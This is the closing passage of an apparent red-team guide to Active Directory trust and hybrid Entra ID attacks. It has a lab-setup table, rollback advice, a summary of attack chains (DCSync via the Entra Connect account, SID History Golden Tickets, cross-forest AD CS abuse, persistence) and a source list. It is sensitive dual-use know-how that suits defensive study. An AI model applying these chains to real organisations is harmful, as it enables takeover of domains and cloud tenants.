| [Microsoft Entra Free developer tenant](https://learn.microsoft.com/en-us/entra/verified-id/how-to-create-a-free-developer-account) | ROADrecon demo on your own tenant | Use the Free tier or an eligible M365 developer sandbox |
| [ROADrecon](https://github.com/dirkjanm/ROADtools) | `roadrecon auth/gather/gui` demo | Use only **your own tenant and authorized accounts**, not a public demo tenant |
| [Microsoft 365 Developer Program](https://developer.microsoft.com/en-us/microsoft-365/dev-program) | Development tenant with sample users and mailboxes | Check the eligibility requirements and the legacy sandbox end policy |

Perform trust attacks **always in a state where you can roll back**. Even in labs, after `sIDHistory` insertion, krbtgt changes, and AZUREADSSOACC$ rotation, **always revert to the original state after success**. Changes on an Entra tenant **can take time to delete and restore**, so before making changes, secure a **full tenant attribute backup** (`roadrecon gather`).

---

## 8. Attacks leading to the next steps

- **From ACL to hybrid**: The combination of DCSync + the Entra Connect MSOL account in the [[Advanced AD - A Complete Guide to ACL Privilege Chains and DCSync|ACL post]] §12 connects directly from **on-prem DCSync to the whole tenant**. Be sure to include **MSOL/Sync_\* accounts** in your ACE audit points.
- **From Kerberos to trusts**: Adding **SID History/Extra SIDs** to the Golden Ticket in the [[Advanced AD - A Complete Guide to Kerberos Ticket Forgery and Delegation Attacks|Kerberos ticket post]] §4 effectively removes the intra-forest boundary. "A child domain is not a security boundary" is the practical principle.
- **From AD CS to forests**: The ESC attacks in the [[Advanced AD - A Complete Guide to AD CS Certificate Attacks|AD CS post]] §3 can issue certificates for services and users in the other forest **when one forest's CA is an Enterprise CA trusted by the other forest**.
- **From internal servers to Entra**: On-prem Exchange in the [[Advanced AD - Attacking Internal Servers (SCCM, MSSQL, WSUS and Exchange)|internal server post]] often shares **the same organization account** with Entra Connect, so after compromising on-prem Exchange, if Conditional Access is weak, the impact also propagates to **cloud Exchange Online mailboxes**.
- **At the end of the chain — post-incident persistence**: Hybrid post-incident persistence is also established **outside the on-prem side**, such as ① adding Entra application permissions ② maintaining forest trusts ③ preserving Linux keytabs. Post-incident recovery does not end with replacing only the `onprem-only` passwords.

---

- Source collection: [Microsoft Learn — Microsoft Entra Connect Sync accounts and permissions](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/reference-connect-accounts-permissions), [Microsoft Learn — Hybrid Identity design](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/plan-hybrid-identity-design-considerations-overview), [Microsoft Learn — Security considerations for trusts](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/security-best-practices/security-considerations-for-trusts), [Microsoft krbtgt reset script](https://github.com/microsoft/New-KrbtgtKeys.ps1), [Microsoft Learn — AD DS audit categories](https://learn.microsoft.com/en-us/windows/security/threat-protection/auditing/advanced-security-audit-policy-settings), [Will Schroeder & Lee Chagolla-Christensen — An ACE Up The Sleeve](https://posts.specterops.io/an-ace-up-the-sleeve-designing-active-directory-dacl-backdoors-5c7fd3f7f38), [harmj0y — Trustpocalypse](https://blog.harmj0y.net/redteaming/domain-trusts-were-not-done-yet/), [adsecurity.org — Trust/Golden Ticket](https://adsecurity.org/?p=1588), [Nestori Syynimaa — AADInternals](https://github.com/Gerenios/AADInternals), [aadinternals.com](https://aadinternals.com), [dirkjanm — ROADtools](https://github.com/dirkjanm/ROADtools), [dirkjanm blog — Entra ID](https://dirkjanm.io/), [CyberArk — Golden SAML](https://www.cyberark.com/resources/threat-research-blog/golden-saml-newly-discovered-attack-technique-forges-authentication-to-cloud-apps), [CyberArk — PTA interception](https://www.cyberark.com/resources/threat-research-blog/azure-active-directory-pass-through-authentication-flaws), [dafthack — GraphRunner](https://github.com/dafthack/GraphRunner), [Fox-IT — adconnectdump](https://github.com/fox-it/adconnectdump), [mimikatz Wiki](https://github.com/gentilkiwi/mimikatz/wiki), [Impacket](https://github.com/fortra/impacket), [Red Hat — SSSD/AD integration](https://access.redhat.com/documentation/en-us/red_hat_enterprise_linux/8/html/integrating_rhel_systems_directly_with_windows_active_directory/), [Samba AD DC official Wiki](https://wiki.samba.org/index.php/Setting_up_Samba_as_an_Active_Directory_Domain_Controller)
